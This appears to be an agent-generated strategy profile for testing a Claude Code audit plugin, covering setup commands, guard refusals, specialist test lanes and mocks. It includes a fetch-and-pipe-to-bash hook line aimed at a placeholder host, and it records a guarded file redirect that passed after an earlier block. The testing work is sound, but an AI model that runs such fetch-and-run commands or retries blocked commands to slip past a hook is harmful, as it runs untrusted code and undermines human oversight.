# Agoge strategy profile: claude-checkup

Claude Code plugin (version still 0.2.2, much unreleased work): 12 audit skills plus 1 orchestrator (`skills/*/SKILL.md`), stdlib Python helpers (`skills/*/scripts/`, `lib/`), and a committed release payload (`dist/claude-checkup/`, built by `dev/bin/build-payload`).

`<S>` is the specialist's own scratch root, written out as a literal path. `<T>` is the target: `/Users/bob/git/src/worktrees/claude-checkup/feature-00031-keep-shell-commands-out-of-reference-pointers`. `F#n` is finding n of `docs/dev/project-management/audit-results/agoge-2026-12-27.md` (78 findings, run at `3e368a2`, no decisions taken). "Seen" means that recon ran it at `419b8ef`. "Carried" means that the morning recon ran it at `3e368a2` and this recon did not repeat it.

**Scope of this run.** Between `3e368a2` and `419b8ef` the product code changed in two files only (PRD 00031):

- `skills/audit-references/scripts/hook_commands.py`: `_exec_targets` splits an exec-form argument that is a shell command.
- `skills/audit-config/scripts/audit_config.py`: `_load` refuses a settings file that is not a regular file.

Two test files and one changelog line go with them. So each lane works in this order: (1) the change, (2) surface that the morning report does not cover, (3) at most three spot checks. Report a known finding by its `F#n` in one line, never as a new finding.

## Surfaces

### Lane setup (every lane reads this first)

```
git clone <T> <S>/clone
python3 -I <S>/clone/dev/bin/build-payload --out <S>/payload
mkdir -p <S>/home/.claude <S>/proj
```

Check that the clone is at `419b8ef`. Then, with `<S>/proj` as the current directory:

```
env -u CLAUDE_CONFIG_DIR -u CLAUDE_CODE_SESSION_ID HOME=<S>/home PYTHONDONTWRITEBYTECODE=1 python3 <S>/payload/skills/<skill>/scripts/<script>.py <flags>
```

- **Run the current code from `<S>/payload`.** Seen: the build is rc 0, 47 files, and all 11 scripts run from it.
- **`<S>/clone/dist/claude-checkup` is the code before PRD 00031.** Seen: it differs from a fresh build in exactly three files (`CHANGELOG.md`, `audit_config.py`, `hook_commands.py`). Use it as the "before" side of a comparison, never as the product.
- Seen, before and after, for the hook `bash` with args `-c`, `/opt/a.sh --password=EXAMPLEVALUE ; /opt/b.sh`: before, one pointer that holds the whole command with the value; after, `bash`, `/opt/a.sh`, `/opt/b.sh`.
- Release 0.2.2 for comparison (carried): `mkdir -p <S>/old`, then `git -C <T> archive v0.2.2 | tar -x -C <S>/old`. It has 7 skills and no `audit-references` (seen).
- Always unset `CLAUDE_CODE_SESSION_ID`: a lane inherits it, and `audit_spend.py` then stops with rc 1 (carried).
- Transcripts go to `<S>/home/.claude/projects/<P>/<session>.jsonl`. `<P>` is the resolved project path (on macOS it starts with `/private`) with every non-alphanumeric character replaced by `-`.
- Rows that the transcript scripts accept (seen): `{"type":"user","cwd":..,"sessionId":..,"timestamp":"2026-12-27T10:00:00.000Z","message":{"role":"user","content":"text"}}`, and `"type":"assistant"` with `"message":{"id":..,"role":"assistant","model":"claude-sonnet-4-5","usage":{"input_tokens":..,"output_tokens":..,"cache_read_input_tokens":..,"cache_creation_input_tokens":..},"content":[{"type":"tool_use","id":"t1","name":"Bash","input":{"command":".."}}]}`. Carried: a tool error is a user row whose content is `[{"type":"tool_result","tool_use_id":"t1","is_error":true,"content":".."}]`. Timestamps must be recent.
- Installed plugin (carried): `plugins/installed_plugins.json` = `{"version":2,"plugins":{"pl@mk":[{"scope":"user","version":"1.0.0","installPath":".."}]}}`, files in `plugins/cache/mk/pl/1.0.0/`.

### Machine guards (warden and aegis)

Lanes have only Read and Bash, no Write tool. A refusal is final: report the probe `unverified` with the refusal text, and do not get the same effect through another command, tool or script.

- **Creating seed files with Bash.** An inline Python heredoc ran each time (five calls on 2026-12-27): `python3 - <<'EOF'` ... `EOF`, with the scratch root passed in an exported `SCRATCH`. It can write JSON and JSONL seeds below `<S>` and run and time the scripts with `subprocess.run(..., timeout=..)` in the same call. Start with this form. Use it for seed data and inline probes in scratch only.
- **Shell redirects are not reliable for this.** `printf ... > <S>/x.py`, `printf ... > <S>/schema.json` and `sed -i` on a file were refused by the Echo hook ("writes source code via redirect-source. Use the Write tool"). Its text says that a second attempt passes; recon did not try. One `printf ... > settings.json` passed, after an earlier blocked call that held the same redirect.
- **`mkfifo` is refused** ("[warden] blocked mkfifo: unknown command"). Do not make a pipe another way. For pipes, use the tests that the project already has (see "Pipes and other special files").
- **`env ... bash <script>` is refused** ("env "bash": bash: needs review").
- Refused earlier the same day (carried): `cat`, `grep`, `find`, file `head`/`tail`, `cat > file <<EOF`, `tee` into `/var/folders`, `env ... /usr/bin/time -l ...`, recursive `rm`. Some shapes of `python3 -c` and `node -e` are refused too (from the dispatch prompt).
- Worked: `mkdir -p`, `git clone`, `ln -s`, `sed -n` to read, `rg`, `diff -r`, `env ... python3 <script>`, `env ... uv run ...`. Carried: `git archive | tar -x`.
- Free disk: 86 GB. Recon's scratch root was 196 MB.

### Test suite (green)

```
env HOME=<S>/home TMPDIR=<S>/tmp UV_CACHE_DIR=<S>/uvcache UV_PYTHON_INSTALL_DIR=<S>/uvpy uv run --no-project --python 3.14 --with pytest python -m pytest . -q -p no:cacheprovider
```

Run from `<S>/clone`, after `mkdir -p <S>/tmp`. Results at `419b8ef` on macOS:

| Python | Result |
|---|---|
| 3.14.10 | 2840 passed, 22 s (seen) |
| `/usr/bin/python3` (3.9) | 2834 passed, 16 s (seen); the 6 missing cases are the huge-integer parameters, not collected on 3.9 (carried reason) |
| 3.10 | not run at this HEAD; 2832 passed at `3e368a2` (carried) |

- The 8 new cases since `3e368a2` belong to PRD 00031.
- `dev/bin/release-checks` was not run at this HEAD. CI was not queried.

### CLI entry points (seen, from `<S>/payload`, seeded config, default `python3` 3.15.3)

| Script | Flags | Result |
|---|---|---|
| `audit-config/scripts/audit_config.py` | `--config-dir --project-dir` | rc 0, JSON |
| `audit-filesystem/scripts/audit_filesystem.py` | `--config-dir` | rc 0, JSON |
| `audit-context/scripts/audit_context.py` | `--config-dir --mcp-tools --context-window` | rc 0, JSON |
| `audit-sessions/scripts/analyze.py` | `--days --claude-dir --projects-dir` | rc 0, JSON |
| `audit-prefix/scripts/audit_prefix.py` | `--project --budget --history --skip-probe --json-only` | rc 0 with `--project <S>/proj --skip-probe --json-only` |
| `audit-authoring/scripts/validate_skill.py <skill-dir>` | none | rc 0 on `audit-config` |
| `audit-references/scripts/references.py` | `--config-dir --project-dir` | rc 0, JSON |
| `audit-tombstones/scripts/tombstones.py` | `--register --config-dir --project-dir` | rc 0 with `references/tombstones.example.json` |
| `audit-native-parity/scripts/parity_report.py` | `--config --register --schema --json-only` | rc 0 with `--schema <file>` (offline) |
| `audit-frictions/scripts/audit_frictions.py` | `--days --project --json-only` | rc 0 |
| `audit-spend/scripts/audit_spend.py` | `--days --budget-prefix --json-only` | rc 0 |

On an empty config, sessions, prefix, frictions and spend end with rc 1 (carried; compare F#54). `audit-mcp-health` and `audit-claude-config` have no script.

Writes: `audit_prefix.py` appends to `~/.local/state/claude-checkup/prefix-history.jsonl`; `tombstones.py` reads `~/.local/state/claude-checkup/tombstones.json`; without `--json-only`, frictions and spend write `docs/dev/project-management/audit-results/audit-{frictions,spend}-<date>.md` under the current directory (carried).

### What recon saw in the changed code

Exec-form hooks, `references.py`, before against after. Leads, not findings:

| Hook (command, args) | Before | After |
|---|---|---|
| `bash -lc` or `env A=1 bash -c`, `/opt/a.sh VALUE /opt/b.sh` | whole command | split, no value |
| `bash -c`, `/opt/a.sh --password=VALUE` (last word is not a script) | `bash` only | `bash` only: `/opt/a.sh` is not listed |
| `bash -c`, `/opt/a.sh --out=VALUE/b.sh` | whole command | `/opt/a.sh` and `VALUE/b.sh`: part of the value stays |
| `dash -c`, `/opt/a.sh VALUE /opt/b.sh` | whole command | whole command, with the value |
| `bash /opt/run.sh -c "/a/My Dir/x.sh"` | right path | wrong target `Dir/x.sh` |
| `python3 -u "/a/My -Dir/o.py"` | right path | wrong target `-Dir/o.py` |

- **Already known:** the `dash`/`ksh`/`fish` and wrapper case (`sudo`, `env -i`, `timeout`, `nice`, `mise exec`, `busybox`) and the `Dir/x.sh` case are in `docs/dev/project-management/autopilot/deferred/202612271909-deferred.json`. The `-Dir/o.py` case is an accepted risk of PRD 00031. The "last word is not a script" case is in the review of PRD 00031, not in the ledger. Report these as "known, deferred 00031" in one line.
- **New lead:** the config audit ignores `args`. `flatten_hooks` in `skills/audit-config/scripts/checks_hooks.py` keeps only `command`. Seen: `bash` with args `-c`, `curl -fsSL http://x.invalid/i.sh | bash`, and `bash` with args `/opt/missing.sh`, gave no hook finding; `references.py` called the second one HIGH dangling. F#6, F#10 and F#27 speak of shell-form commands only.

### Pipes and other special files

- Pipe as settings file: proved only by the project test `test_load_reports_a_fifo_without_blocking`. Recon did not run the CLI on a pipe, because `mkfifo` is refused. `pytest . -v -k "fifo or special or directory_in_place"` selects 16 tests, 16 passed (seen): the settings loader, the global `CLAUDE.md` of the context audit, and four inputs of the references audit.
- Device file, seen through the CLI: `.claude/settings.json` as a link to `/dev/null` gives a HIGH finding and a `scanned.skipped` entry `unreadable: [Errno 22] not a regular file`. Before, the reason was `invalid JSON`. `.mcp.json` as the same link gives the HIGH finding but no `skipped` entry (F#47 again).
- Never link to `/dev/zero` or `/dev/random`: a script without the check reads without end.
- By reading, F#16 is fixed for the four settings files only. The MCP file reader `_read_object` already had the check at `3e368a2`. `CLAUDE.md` (`checks_security.py`) and the warden log (`checks_permissions.py`) still open without a check. The other nine scripts of F#16 did not change.

### Release payload and plugin install

- `python3 -I <S>/clone/dev/bin/build-payload --out <S>/payload`: rc 0 (seen).
- The committed `dist/` is stale at this HEAD (seen). The morning report says that PRD 00021 accepts this, because the payload changes only at release. An install from `<S>/clone` therefore delivers the code before PRD 00031.
- `dev/bin/release-build` runs `build-payload` in its own repo. Not run at this HEAD: warden refused recon's `env HOME=.. bash` form. Carried: a run in the clone was rc 0. Only ever in a clone.
- Carried (Claude Code 2.1.358, `HOME=<S>/home CLAUDE_CONFIG_DIR=<S>/home/.claude`): `claude plugin marketplace add <S>/clone` and `claude plugin install claude-checkup@claude-checkup` are rc 0; `claude plugin validate` is rc 1, reserved name (F#41).
- `dev/bin/release` was **not run** and must not be: it pulls `../claude-plugins` and starts the shared release script.

### Skills in a live session (not established)

Carried: `claude --plugin-dir ... -p "reply ok"` under a scratch config gives "Not logged in", rc 1. The real login was not used. So no SKILL.md behavior (model judgment, dashboard, consent and cleanup steps, MCP rubric) can be verified here.

### Browser, dev server, database

- No browser surface: the only tracked web file is `.herdr/icon.svg` (seen). No HTML, JS or server.
- No dev server, no listening port, no database. Persisted state: prefix history, tombstone register, Markdown reports, and an undo journal and trash root that the model writes, not a script.

### External services

| External | Used by | Reachable |
|---|---|---|
| `claude -p` / Anthropic API | `audit_prefix.py` probe, every skill | no (not logged in under scratch; carried) |
| `https://www.schemastore.org/claude-code-settings.json` | `parity_report.py` default run | carried: rc 0; `--schema <file>` works offline (seen) |
| `claude --version` | `parity_report.py` | yes (carried) |
| Live MCP tool list | `audit-mcp-health`, `audit-context --mcp-tools` | no |
| warden: `<config>/warden-audit.jsonl`, `/warden:review-decisions` | `audit-config`, orchestrator | file can be faked; the command was not tried |
| `jq` | `audit-mcp-health`, `audit-frictions` SKILL.md | carried: yes (1.7.1) |
| `../claude-plugins`, GitHub | release | not tried |

### Defects that PRDs already own

In this tree: backlog 00017, 00018, 00020; `wip/` is empty; hold 00008, 00010, 00015, 00016, 00026, 00037.

- 00018 (backlog): conventions path in the skills (F#77), authoring checks, `Glob` in the authoring skill.
- 00020 (backlog): rule files, `@` imports and hook output in the context budget (part of F#11), context window by model, tool advice of the session audit, TODO scan of the validator.
- 00017 (backlog): an apply layer for fixes. It owns no defect.
- 00037 (hold): central marketplace source (F#78).
- 00031: done, in this HEAD. Its open rest is in the deferred ledger named above.
- 00029 (tombstone candidates in nested commands) and 00033 (frontmatter confinement gaps): not in this tree. Both are recorded as done on their own branches (`feature/00029-...`, `feature/00033-...`) and are not merged here, so their fixes are not in this HEAD. If you meet one, name the PRD and move on.

## Per-specialist strategy

Each lane follows "Lane setup" and runs the scripts of `<S>/payload`.

| Specialist | Verdict | Tactics or reason |
|---|---|---|
| walter | armed | **(1) The change.** A user with exec-form hooks runs `references.py`, then reads the report as `audit-references/SKILL.md` Step 2 says. Existing and missing scripts in real folders below `<S>`: `bash <script>`, `bash -c "<script> --flag"`, `bash -lc "cd <dir> && ./x.sh"`, a path with a space with and without a shell, `~` and `$HOME` in args. Is each listed path one that the user wrote, does the missing one stand out, and does "clean" plus the count of unverified pointers stay honest? Then `audit_config.py` on a project whose settings file links to `/dev/null`: are the reason and the fix text of use? **(2) Thin surface.** The other four pointer kinds of `references.py`, which the morning report barely touches: `mcp-matcher` (configured, missing, pattern, plugin server), `enabled-plugin`, `skill-permission`, `skill-dependency`, each with a valid, a dangling and an uncheckable case. Tombstones from a register of your own: order, age, successor, survivors on disk and in settings. Filesystem: a stale `sessions-index.json` in an active project, memory age, and cited paths that end in `...`. **(3) Spot check:** F#9, F#10, F#12. |
| heidi | armed | Integration only, no db. **(1) The change.** `_load` against its neighbor `_read_object`: the same settings and MCP files as a device link, folder, dangling link, link to a regular file, unreadable file and empty file. Compare finding, `scanned.skipped` and rc between the two readers and with `<S>/clone/dist`. Links to regular settings files must still load (common in dotfile setups). For pipes, only the 16 project tests above. **(2) Thin surface.** Two audits on one settings file: exec-form hooks in `audit_config.py` against `references.py` (the `args` lead above; heidi owns the missing-script, not-executable and unreadable-script half). Hook entries of odd shape (`args` as text, numbers in `args`, `command` missing, `args` empty) in both. Skill text to script contract for `audit-references` and `audit-tombstones`: every field that the skill text names, and what orchestrator Step 5 does with them. **(3) Spot check:** F#13, and F#14 (mocked). Restore modes after `chmod 000`. |
| judy | unarmed | No browser surface: no tracked HTML, JS or server, only `.herdr/icon.svg`. Output is CLI text or JSON and model-written text. |
| wendy | armed | **(1) The change.** The two changelog lines against real runs, 0.2.2 (`<S>/old`), `<S>/clone/dist` and `<S>/payload`. "Now lists the script paths of that command": test commands whose last word is not a script (recon saw no path listed). "Instead of the command text with its inline values": test `VALUE/b.sh`. "A settings or MCP file that is a pipe or another special file is now reported as unreadable": use the device link and the project test. Is the audit-references line right under Fixed, when 0.2.2 has no such audit (compare F#64)? Close the changelog part of F#16 or say what is left. **(2) Thin surface.** `[Unreleased]` now has 56 entries. The morning report says that 14 of 55 were not run or only in part, but it does not name them. By recon's reading these have little or no evidence there: deny list in another file; bare tool names and `rm`/`dd`/`shred` grades; "usage not tracked" and a log with no allow rows (mocked); huge integer and deep nesting; MCP entry that is not an object; hook script metadata or content that cannot be read; stale `sessions-index.json`; unreadable plugin manifest and orphans; tombstone order; the authoring entries on locale, tabs, unsearchable skill folder, missing `lib/`, unlistable `scripts/` and links into unreadable folders. Run each one 0.2.2 against payload. The `audit-mcp-health` entries are model text: only their `jq` commands can run. Print the final table with one verdict for each entry, so that the next run knows which are open. **(3) Spot check** (the lane leads no HIGH finding): F#25, F#37. Never `dev/bin/release`. |
| peggy | armed | Synthetic data only, at least three sizes for each probe, time from `time.perf_counter` and peak memory from `resource.getrusage(RUSAGE_CHILDREN)` inside the heredoc, a timeout on every run. **(1) The change.** The new pattern `-[A-Za-z]*c[A-Za-z]*` is slow on a long `-ccc...!` argument of a shell hook. Seen, one run each: 5,000, 10,000, 20,000 characters took 0.10, 0.28, 1.00 s; before the change 0.04 to 0.05 s. A long plain word `/aaa...sh` after `-c` went from 0.64 to 1.15 s at 20,000. Measure up to 80,000 characters and many hooks, then judge honestly: such input is crafted. Normal configs (100 to 1,000 exec-form hooks) before against after. **(2) Thin surface**, no timing in the morning report: `audit_prefix.py` with a long history file and one very large transcript; `audit_config.py` with a large warden log and its `.1` file (mocked) and with large hook scripts; `validate_skill.py` on a large header (`lib/frontmatter.py`); `parity_report.py` with many hooks and workflows; `audit_filesystem.py` with thousands of projects. **(3) Spot check:** F#15. Report the size of what you leave behind. |
| trudy | armed | Seeded scratch config only, fake secrets only. **(1) The change.** PRD 00031 is a leak fix, so attack it: which exec-form and shell-form hooks still print an inline value in `references.py` output? Try values glued to a path, values that end in a script suffix, quotes, `$(...)`, tabs and newlines, a URL with a login (F#4), `--option=value` forms, several `-c` arguments. Known and deferred: wrappers and `dash`/`ksh`/`fish`. For `_load`: a settings file that links to a device or to a file outside the project (does the report show content of the target?). Do not try to make a pipe. **(2) Thin surface.** The `args` lead above, risk half: exec-form hooks that download and run code, post data or suppress errors against the same lines in shell form (F#6 covers shell form only). Hostile MCP matchers, plugin names, `Skill()` rules and dependency targets in `references.py`: `..`, absolute paths, control characters, links that leave the skill folder. Hostile plugin manifests in `installed_plugins.json` (`installPath` outside the cache). **(3) Spot check:** F#1, F#5, F#8. |

## Mocking strategy

Everything probed this way reports `mocked`, never `verified`.

- `claude -p`: a Python executable named `claude` in `<S>/bin/stub`, put first on `PATH`. It writes one JSONL row `{"type":"assistant","message":{"role":"assistant","usage":{..}}}` to `<config>/projects/<P of the cwd>/probe.jsonl` (carried). Add failing (stderr text), timeout and no-transcript variants. Only for a lane that needs the prefix probe. Lanes have no Write tool, and making an executable source file from Bash was not tried: if a guard refuses it, report the probe `unverified`, or let the master place the stub before the dispatch.
- `claude --version` (parity): the same stub.
- Settings schema: `--schema <S>/schema.json` with a small `{"properties": {...}}` (seen, rc 0). A run without `--schema` uses the real network and is not mocked.
- warden log: `<S>/home/.claude/warden-audit.jsonl`, rows `{"ts": .., "cmd": .., "decision": "allow"}` (shape from `skills/audit-config/scripts/test_checks.py`).
- MCP servers: fake `.claude.json`, `.mcp.json` and plugin manifests with inert commands. `--mcp-tools N` for `audit_context.py`. Live tool matching cannot be mocked.
- Seeded config and transcript files are inputs, not mocks, but claims about real record shapes rest on the test fixtures (`test_frictions_fixtures.py`, `test_spend_fixtures.py`).
- `/warden:review-decisions`, GitHub, release script: not mocked; out of scope.

## Authoring assignments

Durable tests are worth it for the Python surface only, under pytest (command above): `skills/*/scripts/` beside the existing `test_*.py` files, `lib/tests/`, and `dev/tests/` for the payload. They must pass on Python 3.9, 3.10 and 3.14 with stdlib only. Name helper modules `test_*_fixtures.py`, or the payload ships them. First candidates in this run: more exec-form rows in `skills/audit-references/scripts/test_references_rework.py` (a command whose last word is not a script, a value glued to a path), exec-form hooks in the config audit's hook tests, and a device link beside `test_load_reports_a_fifo_without_blocking`. No test that `dist/` equals a fresh build: a stale `dist/` between releases is accepted. No durable tests for SKILL.md behavior beyond the text-contract tests in `lib/tests/`: there is no runner for model behavior. The master authors, on a branch, after the lanes report.

## Pins and vetoes

Human-owned. A veto means that specialist never runs.

Authorization: not asserted

## Freshness stamp

- Recon date: 2026-12-27
- Target HEAD: 419b8efae9796c7336b5b82f831dc4faed3dfdc2
